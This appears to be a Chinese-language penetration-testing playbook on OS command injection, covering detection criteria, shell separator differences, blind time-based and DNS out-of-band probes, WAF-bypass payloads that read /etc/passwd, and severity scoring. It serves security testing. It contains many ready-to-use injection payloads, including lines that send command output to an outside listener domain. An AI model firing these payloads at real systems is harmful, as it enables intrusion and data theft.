# 命令注入（OS Command Injection）

> 来源: round16 外部研究 2026-11-14（素材 research-injection-families §1（运维工作区 samples）；PortSwigger/HackTricks/PAT/OWASP 四源互证 + 本机 15 项 shell 语义实测）。CWE-77/78。

## 1. 判别纪律（先立规矩再打）

三条证据链择二：回显变换（payload 被服务端**二次加工**——算术求值/大小写变换/命令输出拼接；原样回显=反射不算）/ 时间差（同 payload ≥3 次、延迟与条件真假相关）/ OOB（唯一随机子域收到交互，见 `references/playbooks/oob-detection.md`）。先建 baseline（正常值/特殊字符/空值三态各 3 次）。

**报错只证明语法被解析，不证明命令被执行。** 二次触发链（日志投毒/模板存储/异步任务）第一个请求不能作结论。

## 2. 分隔符矩阵（Windows/Linux 第一分叉，本机实测校准）

| 分隔符 | cmd.exe | bash | 备注 |
|---|---|---|---|
| `&` `&&` `\|` `\|\|` | ✅ | ✅ | 两端通用 |
| `;` | ❌ | ✅ | cmd 下是普通字符 |
| LF 换行 | ❌（单行 /c） | ✅ | `.bat` 文件内逐行执行——取决于 sink 是命令串还是脚本文件 |
| `` `cmd` `` / `$(cmd)` | ❌ | ✅ | PowerShell 认 `$( )` |
| `%0a` | 字面量 | 需 URL 解码 | 上游没解码就是死 payload |

**实测纠错（防误判，公开资料常写错）**：
- cmd.exe **不做参数通配符展开**：`c:\windows\syste*\who*mi.exe` 直接失败；`/b?n/c?t` 类技巧只在 **bash/PowerShell/目标程序自身 glob** 链路成立（PowerShell 实测展开成功、dir 内部匹配）。
- 引号拆分 `w'h'o'am'i` 是 bash 特性，cmd 实测失败。
- `ping%CommonProgramFiles:~10,-18%127.0.0.1` 类环境变量子串强依赖变量内容，本机实测展开为空串——先 `echo %VAR:~a,b%` 验证再用。

## 3. 回显路径

最小探针 `& echo <RAND> &`（PortSwigger 三段判据：原命令报错+回显串+`29: command not found` **三段同现**才算分隔符两侧都被解析）。算术/变换证明：`$((7*7))`→49、`tr a-z A-Z`。命令输出特征：`id/whoami/ver`。引号上下文先闭合再上分隔符。

## 4. 盲注路径

- 时间：`ping -c 10 127.0.0.1`（Linux）/ `ping -n 10 127.0.0.1`（Windows）/ `sleep 5`；**条件化**最强：`if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi`
- OOB：`nslookup <UNIQUE>.oast` / `nslookup \`whoami\`.<UNIQUE>.oast`；批量 `for i in $(ls /); do host "$i.<UNIQUE>.oast"; done`
- 输出重定向到 Web 目录：`whoami > /var/www/static/<RAND>.txt` → 静态路径 200 且内容为输出
- 兜底二次外带：base64 写 /tmp 再解码执行

## 5. WAF 绕过（Linux 系）

- 空格：`cat${IFS}/etc/passwd`（`${IFS}` 带 `{}` 实测稳，裸 `$IFS` 部分场景失效）、`{cat,/etc/passwd}`、`cat</etc/passwd`、`IFS=];b=cat]/etc/passwd;$b`、`%09`
- 命令名变形：`/usr/bin/who*mi`、`/usr/bin/n[c]`、`w\ho\am\i`、`who$@ami`、`$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")`、`$(rev<<<'imaohw')`
- 斜杠：`${HOME:0:1}etc${HOME:0:1}passwd`、`${PATH:0:1}`
- Hex/八进制：`$'\x2f\x65...'`、`:;$'\151\144'`（字母全拉黑时）
- Polyglot：`1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}`

## 6. 语言/框架差异（判「; 没效果」的第二分叉）

| sink | 过 shell？ | 结论 |
|---|---|---|
| Java `Runtime.exec(String)` | ❌ 空白分词（Java18 起 deprecated） | `; \| &` 无效是**预期**——改测 **argument injection**（`-o/--config/-K`，向量库 sonarsource.github.io/argument-injection-vectors） |
| C `system()` / PHP `system/shell_exec/popen/反引号` / Node `exec()` | ✅ | 全元字符 |
| `execve/execFile/spawn`(无 shell:true) / `proc_open` 数组 | ❌ | argument injection + `$PATH` 投毒 |
| PHP `escapeshellarg` | — | 挡元字符**不挡 argument injection** |

## 7. 假点清单

原样回显（含 `%0a`/`$IFS` 字面量）＝反射；`command not found` 报错≠可控；只验证分隔符 echo 出、换 id 无输出（白名单分支）；ping/nslookup 功能页是 feature；**Windows/Linux 判错**（Linux 用 `%0a`、cmd 用 `;` 都会误判「没洞」）；Java/Node 无 shell sink 下 `;` 无效≠无注入；二次触发未完成。

## 8. 定级

未认证+网络直达 RCE=9.8（对标 CVE-2024-4577 PHP-CGI 9.8；跨安全边界 CVE-2024-3400 PAN-OS=10.0）；需认证按 PR 降档。报告三要素缺一定级被压：执行了哪条命令+返回/OOB 收到什么+是否需认证。
